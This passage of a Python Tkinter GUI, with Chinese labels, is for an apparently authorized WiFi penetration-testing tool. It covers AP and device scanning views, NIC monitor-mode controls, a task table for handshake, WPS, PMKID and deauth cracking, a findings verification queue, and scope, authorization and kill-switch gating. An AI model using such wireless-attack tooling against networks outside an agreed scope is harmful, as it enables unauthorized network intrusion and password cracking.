        # grey background + grey text, disabled — it must look unusable.
        nic_frame = tk.Frame(parent, bg=BG, highlightbackground=BORDER,
                             highlightthickness=1)
        nic_frame.pack(fill="x", pady=4)
        tk.Label(nic_frame, text="网卡", bg=BG, fg=FG,
                 font=("Monospace", 10, "bold")).pack(side="left", padx=4)
        self._nic_frame = nic_frame
        self._nic_rows: dict[str, tk.Frame] = {}
        self._nic_detail_labels: dict[str, tk.Label] = {}
        self._build_nic_rows()
        self._refresh_nic()

        self.chart = tk.Canvas(parent, bg=CARD, height=70,
                               highlightbackground=BORDER,
                               highlightthickness=1)
        self.chart.pack(fill="x", pady=4)
        self._draw_charts()

    # -- vulnerability-management view: full task table ----------------------
    def _build_vuln_view(self, parent: tk.Frame) -> None:
        tk.Label(parent, text="任务（双击看详情）", bg=BG, fg=FG,
                 font=("Monospace", 11, "bold")).pack(anchor="w")
        tk.Label(parent, text="失败原因会映射到下一步（无握手 / WPS 锁定 / 信号弱 / 词表穷举），见任务详情。",
                 bg=BG, fg=MUTED, font=("Monospace", 10)).pack(anchor="w")
        task_frame = tk.Frame(parent, bg=BG)
        task_frame.pack(fill="both", expand=True, pady=4)
        self.task_tree = ttk.Treeview(task_frame, columns=TASK_COLUMNS,
                                      show="headings", height=10)
        for col in TASK_COLUMNS:
            self.task_tree.heading(col, text=col)
            self.task_tree.column(col, width=TASK_WIDTHS.get(col, 110),
                                  anchor="w", stretch=True)
        tsb = ttk.Scrollbar(task_frame, orient="horizontal", command=self.task_tree.xview)
        self.task_tree.configure(xscrollcommand=tsb.set)
        self.task_tree.pack(side="top", fill="both", expand=True)
        tsb.pack(side="top", fill="x")
        self.task_tree.bind("<Double-1>", self._on_task_double_click)
        self._refresh_tasks()

    # -- verification queue view (v0.4, P0-4) -------------------------------
    def _build_queue_view(self, parent: tk.Frame) -> None:
        tk.Label(parent, text="验证队列（失败结果先到这里，验过才进报告）", bg=BG, fg=FG,
                 font=("Monospace", 11, "bold")).pack(anchor="w")
        tk.Label(parent, text="未验证的结果不进报告汇总表和逐条发现；高严重度判误报 / 无法复现需要第二人复核（复核人 + 理由）。",
                 bg=BG, fg=MUTED, font=("Monospace", 10)).pack(anchor="w")
        queue_cols = ("编号", "任务", "标题", "声称严重度", "状态", "建议结论", "验证人")
        qframe = tk.Frame(parent, bg=BG)
        qframe.pack(fill="both", expand=True, pady=4)
        self.queue_tree = ttk.Treeview(qframe, columns=queue_cols,
                                       show="headings", height=10)
        for col, w in zip(queue_cols, (70, 60, 300, 90, 100, 110, 90)):
            self.queue_tree.heading(col, text=col)
            self.queue_tree.column(col, width=w, anchor="w", stretch=True)
        self.queue_tree.pack(side="top", fill="both", expand=True)
        self.queue_tree.bind("<Double-1>", lambda _e: self._verify_selected_queue())
        qbtns = tk.Frame(parent, bg=BG)
        qbtns.pack(fill="x", pady=2)
        tk.Button(qbtns, text="验证选中条目…", bg=BLUE, fg="white",
                  command=self._verify_selected_queue).pack(side="left", padx=2)
        tk.Button(qbtns, text="重新打开选中条目", bg=CARD, fg=FG,
                  command=self._reopen_selected_queue).pack(side="left", padx=2)
        self._refresh_queue()

    def _refresh_queue(self) -> None:
        if not hasattr(self, "queue_tree"):
            return
        for row in self.queue_tree.get_children():
            self.queue_tree.delete(row)
        for q in self.store.list_queue():
            self.queue_tree.insert("", "end", values=(
                q["queue_no"], q["task_id"], q["title"],
                q["claimed_severity"], q["status"],
                q.get("suggested_outcome", "") or "—",
                q.get("verifier", "") or "—"))

    def _selected_queue_id(self) -> int | None:
        sel = self.queue_tree.selection()
        if not sel:
            return None
        vals = self.queue_tree.item(sel[0], "values")
        if not vals:
            return None
        for q in self.store.list_queue():
            if q["queue_no"] == vals[0]:
                return q["id"]
        return None

    def _verify_selected_queue(self) -> None:
        qid = self._selected_queue_id()
        if qid is None:
            self._alert("未选条目", "请先在验证队列里点选一条。")
            return
        item = self.store.get_queue_item(qid)
        if item is None:
            return
        win = tk.Toplevel(self.root)
        win.title(f"验证 {item['queue_no']}")
        win.configure(bg=BG)
        tk.Label(win, text=f"{item['queue_no']} {item['title']}\n"
                           f"声称严重度：{item['claimed_severity']}　建议结论："
                           f"{item.get('suggested_outcome', '') or '—'}",
                 bg=BG, fg=FG, font=("Monospace", 10), justify="left").pack(
                     anchor="w", padx=12, pady=6)
        tk.Label(win, text="验证结论：", bg=BG, fg=FG).pack(anchor="w", padx=12)
        outcome_var = tk.StringVar(win, value="已确认")
        tk.OptionMenu(win, outcome_var, "已确认", "误报", "无法复现",
                      "需客户确认").pack(anchor="w", padx=12)
        entries: dict[str, tk.Entry] = {}
        for label, key in (("验证人：", "verifier"), ("理由 / 证据：", "reason"),
                          ("复核人（高严重度判误报/无法复现必填）：", "reviewer"),
                          ("复核理由：", "review_note"),
                          ("CVSS 向量（人工注明，未评可留空）：", "cvss"),
                          ("CWE（待填可留空）：", "cwe")):
            tk.Label(win, text=label, bg=BG, fg=FG).pack(anchor="w", padx=12)
            ent = tk.Entry(win, bg=CARD, fg=FG, width=60)
            ent.pack(fill="x", padx=12)
            entries[key] = ent

        def _submit():
            try:
                updated = self.store.verify_queue_item(
                    qid, outcome_var.get(),
                    verifier=entries["verifier"].get(),
                    reason=entries["reason"].get(),
                    reviewer=entries["reviewer"].get(),
                    review_note=entries["review_note"].get(),
                    cvss=entries["cvss"].get(), cwe=entries["cwe"].get())
            except ValueError as exc:
                self._alert("验证被拒", str(exc))
                return
            if not self._audit_event(
                    "批准", action=f"队列验证 {item['queue_no']} → {updated['status']}",
                    target=item["asset"], detail_ref=entries["reason"].get()[:120],
                    result=updated["status"]):
                self._audit_fail_closed("队列验证审计写入")
            self.log(f"队列 {item['queue_no']} 已验证：{updated['status']}（验证人 {updated['verifier']}）")
            self._refresh_queue()
            win.destroy()

        tk.Button(win, text="提交验证结论", bg=BLUE, fg="white",
                  command=_submit).pack(padx=12, pady=8, anchor="w")
        tk.Button(win, text="取消", bg=CARD, fg=FG,
                  command=win.destroy).pack(padx=12, pady=4, anchor="w")

    def _reopen_selected_queue(self) -> None:
        qid = self._selected_queue_id()
        if qid is None:
            self._alert("未选条目", "请先在验证队列里点选一条。")
            return
        reason = self._ask_text("重新打开", "重开原因（出现新证据 / 版本变化）：")
        if reason is None:
            return
        try:
            item = self.store.reopen_queue_item(qid, reason or "")
        except ValueError as exc:
            self._alert("重开被拒", str(exc))
            return
        self.log(f"队列 {item['queue_no']} 已重新打开：{reason or '出现新证据'}")
        self._refresh_queue()

    # -- defense view: RESERVED placeholder only (v0.4) ----------------------
    def _build_defense_view(self, parent: tk.Frame) -> None:
        tk.Label(parent, text="防守（预留，待日后增补）", bg=BG, fg=FG,
                 font=("Monospace", 11, "bold")).pack(anchor="w", pady=4)
        tk.Label(parent, text="防守自动拦截 / 锁定 / 追踪在职业平台也只有设计稿，未建成；"
                              "这里只留位置，不实现、不自动处置。",
                 bg=BG, fg=MUTED, font=("Monospace", 10)).pack(anchor="w")
        for name, note in (
                ("监控（预留）", "监控 → 发现：扫描 / 弱口令尝试告警，留位。"),
                ("告警（预留）", "告警分流：误报不直接触发处置，留位。"),
                ("自动拦截（预留，未建）", "只有可逆防御白名单里的动作才允许自动，名单未建，不自动。"),
                ("锁定 / 追踪（预留，未建）", "锁源 IP / 锁账号 / 锁本机 + 追踪时间线，留位。")):
            card = tk.Frame(parent, bg=CARD, highlightbackground=BORDER,
                            highlightthickness=1)
            card.pack(fill="x", pady=4)
            tk.Label(card, text=f"{name}  ——  预留", bg=CARD, fg=FG,
                     font=("Monospace", 11, "bold")).pack(side="left", padx=8, pady=6)
            tk.Label(card, text=note, bg=CARD, fg=MUTED,
                     font=("Monospace", 10)).pack(side="left", padx=8)

    # -- report view: export + pre-flight summary ----------------------------
    def _build_report_view(self, parent: tk.Frame) -> None:
        tk.Label(parent, text="实验报告", bg=BG, fg=FG,
                 font=("Monospace", 11, "bold")).pack(anchor="w", pady=4)
        tk.Button(parent, text="导出报告 / 证据包", bg=BLUE, fg="white",
                  font=("Monospace", 11, "bold"), activebackground=BLUE_DARK,
                  command=self._export_report).pack(anchor="w", pady=4)
        tk.Button(parent, text="历史归档", bg=CARD, fg=FG,
                  command=self._show_history).pack(anchor="w", pady=2)
        self.report_lbl = tk.Label(parent, text="", bg=BG, fg=FG,
                                   font=("Monospace", 10), justify="left",
                                   anchor="w")
        self.report_lbl.pack(anchor="w", pady=6)
        self._refresh_report_view()

    def _refresh_report_view(self) -> None:
        stats = self.store.stats()
        items = self._preflight_items()
        pre = "\n".join(
            f"  {'演示' if g is None else ('✓' if g else '✗')} {n}（{d}）"
            for n, g, d in items)
        self.report_lbl.config(
            text=f"任务统计：总数 {stats['total']}，已发现 {stats['found']}，"
                 f"攻击中 {stats['attacking']}，已破解 {stats['cracked']}，"
                 f"失败 {stats['failed']}，成功率 {stats['success_rate']:.0f}%\n"
                 f"验证队列：{self.store.queue_stats()}\n"
                 f"自检：\n{pre}\n\n报告按十节模板排版（封面 / 摘要 / 范围与授权 / 方法论与局限 / "
                 "发现汇总 / 逐条发现 / 攻击链 / 修复路线图 / 复测 / 附录），见导出文件 report.html。"
                 "未验证的发现不进报告正文，只进待验证清单。")

    # -- Web view: reserved items only, no implementation ---------------------
    def _build_web_view(self, parent: tk.Frame) -> None:
        from web.stub import WEB_RESERVED_ITEMS
        tk.Label(parent, text="Web 功能（预留，待日后增补）", bg=BG, fg=FG,
                 font=("Monospace", 11, "bold")).pack(anchor="w", pady=4)
        tk.Label(parent, text="这三项只留位置，不实现、不启动任何子进程；"
                              "补进时不改 WiFi 结构，同样只打约定目标。",
                 bg=BG, fg=MUTED, font=("Monospace", 10)).pack(anchor="w")
        for item in WEB_RESERVED_ITEMS:
            card = tk.Frame(parent, bg=CARD, highlightbackground=BORDER,
                            highlightthickness=1)
            card.pack(fill="x", pady=4)
            tk.Label(card, text=f"{item['name']}  ——  预留", bg=CARD, fg=FG,
                     font=("Monospace", 11, "bold")).pack(side="left", padx=8, pady=6)
            tk.Label(card, text=f"工具名：{item['tool']}", bg=CARD, fg=MUTED,
                     font=("Monospace", 10)).pack(side="left", padx=8)
            tk.Button(card, text="预留，待日后增补", bg=CARD, fg=MUTED,
                      command=lambda n=item['name']: self._on_web_reserved(n)
                      ).pack(side="right", padx=8, pady=4)

    def _on_web_reserved(self, name: str) -> None:
        self._alert("Web 预留", f"{name}：预留，待日后增补。\n\n现在不实现、不执行。")
        self.log(f"Web 预留项被点击：{name}（预留，未执行）。")

    def _on_dash_ap_select(self, _event=None) -> None:
        """Dashboard AP listbox: mirror the selection into the WiFi
        view's listbox, then show that AP's devices.

        Guarded by _syncing_ap_selection: programmatic selection_set
        fires <<ListboxSelect>> too, so without the guard the two
        listboxes ping-pong each other forever (v0.4 freeze on Kali
        when the user clicked asus3000 in the AP list).
        """
        if getattr(self, "_syncing_ap_selection", False):
            return
        sel = self.dash_ap_list.curselection()
        if not sel:
            return
        self._syncing_ap_selection = True
        try:
            self.ap_list.selection_clear(0, "end")
            self.ap_list.selection_set(sel[0])
        finally:
            self._syncing_ap_selection = False
        ap = self._selected_ap()
        if ap:
            self._show_devices(ap["bssid"])

    # -- data ---------------------------------------------------------------
    def _load_demo_or_empty(self) -> None:
        if self.demo:
            self.aps, self.stations = parse_airodump_csv(DEMO_CSV)
            self._refresh_ap_list()
            if self.aps:
                self.ap_list.selection_set(0)
                self.dash_ap_list.selection_set(0)
            self._show_devices(self.aps[0]["bssid"] if self.aps else "")
            self._draw_charts()

    def _refresh_ap_list(self) -> None:
        # Short display form so the list fits in 34 chars; the full
        # BSSID stays in self._ap_display_order for selection mapping.
        # v0.4.16 fix (Kali 2026-11-30): the scan refresh used to
        # delete(0, "end") and re-insert every AP, which wiped the
        # user's AP selection on every scan update — the user had only
        # the seconds between two updates to pick an AP and then a
        # device. Preserve the selected BSSID across the rebuild.
        sel = self._selected_ap()
        sel_bssid = sel["bssid"] if sel else None
        self._ap_display_order = sort_aps(self.aps, "signal")
        self.ap_list.delete(0, "end")
        self.dash_ap_list.delete(0, "end")
        restore = None
        for idx, ap in enumerate(self._ap_display_order):
            text = (f"{ap['ssid']} …{ap['bssid'][-8:]} "
                    f"CH{ap['channel']} {ap['power']}dBm")
            self.ap_list.insert("end", text)
            self.dash_ap_list.insert("end", text)
            if sel_bssid and ap["bssid"] == sel_bssid:
                restore = idx
        if restore is not None:
            self._syncing_ap_selection = True
            try:
                self.ap_list.selection_set(restore)
                self.dash_ap_list.selection_set(restore)
            finally:
                self._syncing_ap_selection = False

    def _on_dev_sort(self, col: str) -> None:
        key = {"信号dBm": "signal", "数据包数": "packets", "MAC": "mac"}.get(col)
        if not key:
            return
        reverse = not self._dev_sort[1] if self._dev_sort[0] == key else False
        self._dev_sort = (key, reverse)
        self.stations = sort_devices(self.stations, key, reverse=reverse)
        sel = self._selected_ap()
        self._show_devices(sel["bssid"] if sel else "")

    def _selected_ap(self) -> dict | None:
        sel = self.ap_list.curselection()
        if not sel:
            return None
        # The listboxes show the sorted display order, not self.aps.
        order = getattr(self, "_ap_display_order", None) or self.aps
        return order[sel[0]] if sel[0] < len(order) else None

    def _on_dev_select(self, _event=None) -> None:
        pass  # selection is read on demand by _deauth_selected_station

    def _selected_station(self) -> dict | None:
        sel = self.dev_tree.selection()
        if not sel:
            return None
        vals = self.dev_tree.item(sel[0], "values")
        if not vals:
            return None
        for st in self.stations:
            if st["mac"] == vals[0]:
                return st
        return {"mac": vals[0], "bssid": vals[4]}

    def _show_devices(self, bssid: str) -> None:
        # v0.4.16 fix (Kali 2026-11-30): same wipe as the AP list —
        # rebuilding the device tree on every scan update cleared the
        # user's device selection too. Preserve the selected MAC.
        sel_station = self._selected_station()
        sel_mac = sel_station["mac"] if sel_station else None
        for row in self.dev_tree.get_children():
            self.dev_tree.delete(row)
        restore = None
        for st in self.stations:
            if bssid and st["bssid"] != bssid:
                continue
            is_own = st["mac"] == nic.WLAN1_MAC
            in_scope = st["bssid"] in self.scope.bssids
            flag = "本机" if is_own else ("约定目标" if in_scope else "")
            online = "在线" if st["last_seen"] else "未知"
            iid = self.dev_tree.insert("", "end", values=(
                st["mac"], _oui(st["mac"]), "", st["power"],
                st["bssid"], st["first_seen"], st["last_seen"],
                st["packets"], online, flag))
            if sel_mac and st["mac"] == sel_mac:
                restore = iid
        if restore is not None:
            self.dev_tree.selection_set(restore)

    def _on_ap_select(self, _event=None) -> None:
        # Same guard as _on_dash_ap_select: the mirror selection_set
        # below fires <<ListboxSelect>> on the other listbox.
        if getattr(self, "_syncing_ap_selection", False):
            return
        ap = self._selected_ap()
        if ap:
            sel = self.ap_list.curselection()
            if sel:
                self._syncing_ap_selection = True
                try:
                    self.dash_ap_list.selection_clear(0, "end")
                    self.dash_ap_list.selection_set(sel[0])
                finally:
                    self._syncing_ap_selection = False
            self._show_devices(ap["bssid"])

    def _refresh_tasks(self) -> None:
        for row in self.task_tree.get_children():
            self.task_tree.delete(row)
        stats = self.store.stats()
        for key, val in (("已发现", stats["found"]), ("攻击中", stats["attacking"]),
                         ("已破解", stats["cracked"])):
            self.stat_lbls[key].config(text=str(val))
        self.stat_lbls["成功率"].config(text=f"{stats['success_rate']:.0f}%")
        # Success-rate bar under the 成功率 card (counselor style).
        if self.success_bar is not None and self.success_bar_fill is not None:
            try:
                w = self.success_bar.winfo_width() or 200
                self.success_bar.coords(
                    self.success_bar_fill, 0, 0,
                    max(0, int(w * stats["success_rate"] / 100.0)), 8)
            except tk.TclError:
                pass
        self._refresh_recent_and_today()
        self._refresh_distribution()
        for t in self.store.list_tasks():
            progress = t.get("progress") or 0
            self.task_tree.insert("", "end", values=(
                t["id"], t["ssid"], t["bssid"], t["channel"], t["state"],
                t["method"], f"{progress:.0f}%",
                _fmt_elapsed(self.store.elapsed_s(t["id"])),
                t["next_step"] or t["result"] or ""))

    def _preflight_items(self) -> list:
        """Honest pre-flight: (name, good|None, detail).

        good=None means '演示（未实测）' — never a fake ✓.
        """
        if self.demo:
            return [
                (f"{self._monitor_iface}", None, "演示（未实测）"),
                ("sage.policy.txt 存在", None, "演示（未实测）"),
                ("hashcat 可用", None, "演示（未实测）"),
                ("本地 AI 已连接", None, "演示（未实测）"),
                ("范围白名单已加载", len(self.scope.entries) > 0, f"{len(self.scope.entries)} 条"),
                ("授权校验（有效期+哈希）", self.scope.authorization_ok(), self.scope.auth_reason),
                ("Kill Switch 状态", not self.killswitch.is_locked(),
                 "已锁定：需解除锁定" if self.killswitch.is_locked() else "未锁定"),
            ]
        # v0.4.2: monitor interfaces report `state UNKNOWN` in ip link
        # (no carrier) while UP and capturing — state == "UP" refused a
        # working wlan1mon. nic.wlan1mon_ready() checks type monitor +
        # the UP flag instead. v0.4.11: the monitor interface is the
        # detected one (default wlan1mon).
        wlan1mon, wlan1mon_reason = nic.wlan1mon_ready(self._monitor_iface)
        sage_path = os.path.expanduser("~/sage.policy.txt")
        sage_ok = os.path.exists(sage_path) and os.path.getsize(sage_path) > 0
        pmkid_ok, _ = pmkid_tools_present()
        ok, via = ai_bridge.check_ai_available()
        return [
            (f"{self._monitor_iface}", wlan1mon, wlan1mon_reason),
            ("sage.policy.txt 存在", sage_ok, sage_path),
            ("hashcat 可用", bool(shutil.which("hashcat")), "which hashcat"),
            ("本地 AI 已连接", ok, via),
            ("PMKID 工具", pmkid_ok, "hcxdumptool + hcxpcapngtool（缺失则 PMKID 按钮禁用）"),
            ("范围白名单已加载", len(self.scope.entries) > 0, f"{len(self.scope.entries)} 条"),
            ("授权校验（有效期+哈希）", self.scope.authorization_ok(), self.scope.auth_reason),
            ("Kill Switch 状态", not self.killswitch.is_locked(),
             "已锁定：需解除锁定" if self.killswitch.is_locked() else "未锁定"),
        ]

    def _refresh_preflight(self) -> None:
        parts = []
        for name, good, detail in self._preflight_items():
            mark = "演示" if good is None else ("✓" if good else "✗")
            parts.append(f"{mark} {name}（{detail}）")
        self.preflight_lbl.config(text="自检： " + "  ".join(parts))

    def _build_nic_rows(self) -> None:
        """(Re)build the NIC panel rows from detected interfaces.

        The channel button is enabled only for monitor-mode rows
        (v0.4.11 — any monitor interface, not only wlan1mon); eth0
        rows are visibly grey and disabled. Rows are rebuilt when
        the interface set changes (e.g. wlan1mon created/deleted).
        """
        for frame in self._nic_rows.values():
            frame.destroy()
        self._nic_rows = {}
        self._nic_labels = {}
        self._nic_detail_labels = {}
        for row in nic.interface_status():
            iface = row["name"]
            frame = tk.Frame(self._nic_frame, bg=BG)
            frame.pack(side="left", padx=6)
            self._nic_rows[iface] = frame
            note = "（仅显示，不可用）" if iface == "eth0" else ""
            lbl = tk.Label(frame, text=f"{iface}{note}: ?", bg=BG, fg=FG,
                           font=("Monospace", 9))
            lbl.pack(anchor="w")
            self._nic_labels[iface] = lbl
            detail = tk.Label(frame, text="", bg=BG, fg=MUTED,
                              font=("Monospace", 8))
            detail.pack(anchor="w")
            self._nic_detail_labels[iface] = detail
            btns = tk.Frame(frame, bg=BG)
            btns.pack(anchor="w")
            is_monitor = row.get("mode") == "monitor"
            for action, text in (("switch", "切换"), ("channel", "换信道"),
                                 ("stop", "停止"), ("start", "启动")):
                state = "disabled" if iface == "eth0" else "normal"
                if action == "channel" and not is_monitor:
                    state = "disabled"
                if state == "disabled":
                    # Visibly grey, not just state="disabled": grey bg/fg.
                    tk.Button(btns, text=text, bg=DISABLED_BG, fg=DISABLED_FG,
                              disabledforeground=DISABLED_FG,
                              activebackground=DISABLED_BG,
                              font=("Monospace", 9), state="disabled",
                              command=lambda i=iface, a=action: self._on_nic_action(i, a)
                              ).pack(side="left", padx=1)
                else:
                    tk.Button(btns, text=text, bg=CARD, fg=FG,
                              font=("Monospace", 9),
                              command=lambda i=iface, a=action: self._on_nic_action(i, a)
                              ).pack(side="left", padx=1)

    def _refresh_nic(self) -> None:
        rows = nic.interface_status()
        if {r["name"] for r in rows} != set(self._nic_rows):
            self._build_nic_rows()
        for row in rows:
            lbl = self._nic_labels.get(row["name"])
            if lbl:
                lbl.config(text=f"{row['name']}: {row['mode'] or '?'} "
                                f"CH{row['channel'] or '?'} {row['state'] or '?'}")
            detail = self._nic_detail_labels.get(row["name"])
            if detail is not None:
                mon = row.get("monitor")
                mon_txt = "监听✓" if mon is True else ("监听✗" if mon is False else "监听?")
                inj = (row.get("injection") or "未测")
                if len(inj) > 24:
                    inj = inj[:24] + "…"
                detail.config(text=f"{row.get('driver') or '驱动?'} · "
                                   f"{row.get('chipset') or '芯片?'} · "
                                   f"{row.get('role') or ''} · {mon_txt} · 注入{inj}")

    def _draw_charts(self) -> None:
        c = self.chart
        c.delete("all")
        c.create_text(8, 10, anchor="w", text="信号 / 信道",
                      fill=FG, font=("Monospace", 10))
        x = 8
        for ap in self.aps or []:
            try:
                power = abs(int(ap["power"]))
            except (ValueError, TypeError):
                power = 50
            h = max(6, 50 - power // 2)
            c.create_rectangle(x, 60 - h, x + 24, 60, fill=GREEN, outline=BORDER)
            c.create_text(x + 12, 66, text=f"CH{ap['channel']}", fill=FG,
                          font=("Monospace", 8))
            x += 36

    # -- logging / queue ------------------------------------------------------
    def log(self, line: str) -> None:
        # v0.4.10: both stores are capped. The list used to grow
        # without bound and the Text widget with it (see the module
        # constants above); the widget is trimmed in chunks so a
        # flood pays one delete per chunk, not one per line.
        self._log_lines.append(line)
        if len(self._log_lines) > LOG_MAX_LINES:
            del self._log_lines[:len(self._log_lines) - LOG_MAX_LINES]
        try:
            self.log_text.insert("end", line + "\n")
            self._log_widget_lines += line.count("\n") + 1
            if self._log_widget_lines > LOG_MAX_LINES + LOG_TRIM_CHUNK:
                excess = self._log_widget_lines - LOG_MAX_LINES
                self.log_text.delete("1.0", f"{excess + 1}.0")
                self._log_widget_lines -= excess
            self.log_text.see("end")
        except tk.TclError:
            pass

    def _drain_queue(self) -> None:
        # v0.4.10: bound the log work per tick. A flooding child
        # used to fill the queue faster than the main thread could
        # insert lines into the Text widget, so _drain_queue never
        # returned and the GUI froze (sandbox: the mainloop probe
        # fired once in 155 s). Only informational log lines are
        # capped and dropped; progress / scan / task_done are
        # always handled, so a task outcome can never be starved
        # behind a log flood.
        log_done = 0
        dropped = 0
        while True:
            try:
                kind, payload = self._ui_queue.get_nowait()
            except queue.Empty:
                break
            if kind == "log":
                if log_done >= LOG_MAX_PER_TICK:
                    dropped += 1
                    continue
                log_done += 1
                self.log(payload)
            elif kind == "progress":
                tid, parsed = payload
                progress = None
                speed = ""
                if isinstance(parsed.get("progress"), (int, float)):
                    progress = float(parsed["progress"])
                elif isinstance(parsed.get("progress"), (tuple, list)):
                    progress = float(parsed["progress"][2])
                if parsed.get("speed"):
                    speed = str(parsed["speed"])
                self.store.update_progress(tid, progress=progress, speed=speed)
                self._refresh_tasks()
            elif kind == "scan":
                aps, stations = payload
                self.aps, self.stations = aps, stations
                self._refresh_ap_list()
                ap = self._selected_ap()
                self._show_devices(ap["bssid"] if ap else "")
                self._draw_charts()
                self._refresh_tasks()
            elif kind == "task_done":
                tid, state, note = payload
                self.parallel.unregister(tid)
                try:
                    self.store.transition(tid, state, note=note)
                except ValueError:
                    pass
                task = self.store.get_task(tid)
                if task is not None:
                    if state == "已破解":
                        if not self._audit_event(
                                "执行", action=f"任务 #{tid} {task['method']} 已破解",
                                target=f"{task['ssid']} {task['bssid']}",
                                detail_ref=f"握手文件：{task.get('handshake_file', '')}",
                                result="已破解"):
                            self._audit_fail_closed("任务完成审计写入")
                    elif state == "失败":
                        if not self._audit_event(
                                "执行", action=f"任务 #{tid} {task['method']} 失败",
                                target=f"{task['ssid']} {task['bssid']}",
                                detail_ref=note, result="失败：已入验证队列"):
                            self._audit_fail_closed("任务完成审计写入")
                self._refresh_tasks()
                self._refresh_queue()
        if dropped:
            self.log(f"[日志限流：本轮丢弃 {dropped} 行子进程输出，"
                     f"只保留前 {LOG_MAX_PER_TICK} 行]")

    # -- Topmost modal dialogs (v0.4.11 audit fix) -----------------------
    # Tk's stock simpledialog/messagebox dialogs can slip behind the
    # main window on GNOME (Kali 2026-11-24 13:22: the WPS -p PIN
    # dialog vanished without OK and the whole GUI went unclickable
    # while the clock kept ticking — the hidden dialog still held
    # the modal grab). Every modal dialog in this GUI goes through
    # these helpers, which pin the dialog on top of the main window
    # (transient + -topmost + grab + focus) so it can never hide
    # behind it and wedge the GUI.
    def _modal_dialog(self, title, message, entry=False, show=None,
                      confirm=False, integer=False, minvalue=None,
                      maxvalue=None):
        """One modal dialog, pinned on top. Returns the typed string
        (entry), an int (integer), True/False (confirm), or True on
        OK (alert); None on cancel/close for entry and integer."""
        win = tk.Toplevel(self.root)
        win.title(title)
        win.transient(self.root)
        win.attributes("-topmost", True)
        win.resizable(False, False)
        tk.Label(win, text=message, bg=CARD, fg=FG, justify="left",
                 wraplength=420).pack(padx=14, pady=(12, 8))
        var = tk.StringVar(win)
        ent = None
        if entry or integer:
            ent = tk.Entry(win, textvariable=var, show=show or "",
                           width=40, bg=CARD, fg=FG,
                           insertbackground=FG)
            ent.pack(padx=14, pady=(0, 8))
        err = tk.Label(win, text="", bg=CARD, fg="#ff5555")
        err.pack(padx=14)
        result = {"value": None}

        def _ok(_evt=None):
            if integer:
                try:
                    value = int(var.get().strip())
                except ValueError:
                    err.config(text="请输入一个整数。")
                    return
                if minvalue is not None and value < minvalue:
                    err.config(text=f"不能小于 {minvalue}。")
                    return
                if maxvalue is not None and value > maxvalue:
                    err.config(text=f"不能大于 {maxvalue}。")
                    return
                result["value"] = value
            elif entry:
                result["value"] = var.get()
            else:
                result["value"] = True
            win.destroy()

        def _cancel(_evt=None):
            result["value"] = False if confirm else None
            win.destroy()

        btns = tk.Frame(win, bg=CARD)
        btns.pack(padx=14, pady=(0, 12))
        tk.Button(btns, text="OK", width=10, bg=CARD, fg=FG,
                  font=("Monospace", 9), command=_ok).pack(side="left", padx=4)
        if entry or integer or confirm:
            tk.Button(btns, text="Cancel", width=10, bg=CARD, fg=FG,
                      font=("Monospace", 9), command=_cancel).pack(
                          side="left", padx=4)
        win.bind("<Return>", _ok)
        win.bind("<Escape>", _cancel)
        win.protocol("WM_DELETE_WINDOW", _cancel)
        win.grab_set()
        win.lift()
        # Re-assert -topmost once the window exists (some WMs only
        # honour the hint on map; harmless to set twice).
        win.update_idletasks()
        win.attributes("-topmost", True)
        if ent is not None:
            ent.focus_set()
        else:
            win.focus_set()
        win.wait_window()
        return result["value"]

    def _alert(self, title, message):
        self._modal_dialog(title, message)

    def _confirm(self, title, message):
        return bool(self._modal_dialog(title, message, confirm=True))

    def _ask_text(self, title, prompt, show=None):
        return self._modal_dialog(title, prompt, entry=True, show=show)

    def _ask_int(self, title, prompt, minvalue=None, maxvalue=None):
        return self._modal_dialog(title, prompt, integer=True,
                                  minvalue=minvalue, maxvalue=maxvalue)

    # -- NIC actions (P0) -----------------------------------------------------
    def _on_nic_action(self, iface: str, action: str) -> None:
        if iface == "eth0":
            self.log("eth0 仅显示状态，不可停/不可切。")
            return
        if self.demo:
            self.log(f"演示模式：网卡操作 {iface} {action} 未执行（样例）。")
            return
        if action == "stop":
            # Stop tasks using the interface first, then the interface.
            self.on_stop()
            cmds = nic.stop_interface_commands(iface)
        elif action == "start":
            cmds = nic.start_interface_commands(iface)
        elif action == "switch":
            if iface == self._monitor_iface:
                ready, _ = nic.wlan1mon_ready(self._monitor_iface)
                cmds = (nic.stop_interface_commands(iface) if ready
                        else nic.start_interface_commands(iface))
            else:
                rows = {r["name"]: r for r in nic.interface_status()}
                state = rows.get(iface, {}).get("state", "")
                cmds = (nic.stop_interface_commands(iface) if state == "UP"
                        else nic.start_interface_commands(iface))
        elif action == "channel":
            # v0.4.11: any monitor-mode interface, not only wlan1mon.
            rows = {r["name"]: r for r in nic.interface_status()}
            if rows.get(iface, {}).get("mode") != "monitor":
                self.log(f"换信道只允许对监听口（{iface} 不是 monitor）。")
                return
            ch = self._ask_int("换信道", f"{iface} 目标信道（1-14 / 36 / 44 / 149）：",
                                         minvalue=1, maxvalue=200)
            if ch is None:
                return
            ok, reason = nic.switch_channel(ch, self._monitor_iface, self._attack_iface)
            self.log(f"换信道 {iface} → {ch}：{'PASS' if ok else 'FAIL'}（{reason}）")
            self._refresh_nic()
            return
        else:
            return
        for res in nic.run_commands(cmds):
            self.log(f"网卡 {iface} {action}：{' '.join(res['cmd'])} → rc={res['rc']} {res['out'][:120]}")
        if iface == self._monitor_iface and action in ("start", "switch"):
            # The v2 script needs root (iw/ip); the GUI runs as a normal
            # user, so its start fails rc=255 'Operation not permitted'.
            # Say so plainly instead of leaving the cryptic rc behind.
            ready, reason = nic.wlan1mon_ready(self._monitor_iface)
            if not ready:
                self.log(f"网卡 {iface} 启动未成功（界面无 sudo 权限）：请在终端跑 "
                         "sudo ~/setup-wlan1mon-v2.sh 6，再点实时扫描。")
        self._refresh_nic()
        self._refresh_preflight()

    # -- attack start (P0) ------------------------------------------------------
    def _start_attack(self, method: str) -> None:
        # v0.4 gate: Kill Switch lock, authorization, audit health —
        # checked BEFORE any scope check or subprocess.
        allowed, gate_reason = self._gate_active_action("attack")
        if not allowed:
            self.log(f"主动动作被拒：{gate_reason}")
            self._alert("主动动作被拒", gate_reason)
            self._audit_event("拒绝", action=f"开始攻击 {method}",
                              result=f"拒绝：{gate_reason}")
            return
        ap = self._selected_ap()
        if not ap:
            self._alert("未选目标", "请先在 AP 列表里点选一个目标。")
            return
        ok, reason = self.scope.check(ssid=ap["ssid"], bssid=ap["bssid"])
        if not ok:
            self.log(f"越界拒绝：{reason}，未启动任何子进程。")
            self._alert("越界拒绝", reason)
            return
        if method == "pmkid":
            ok2, reason2 = pmkid_tools_present()
            if not ok2:
                # No dead end: the documented fallback for missing
                # PMKID tools is the handshake chain (see
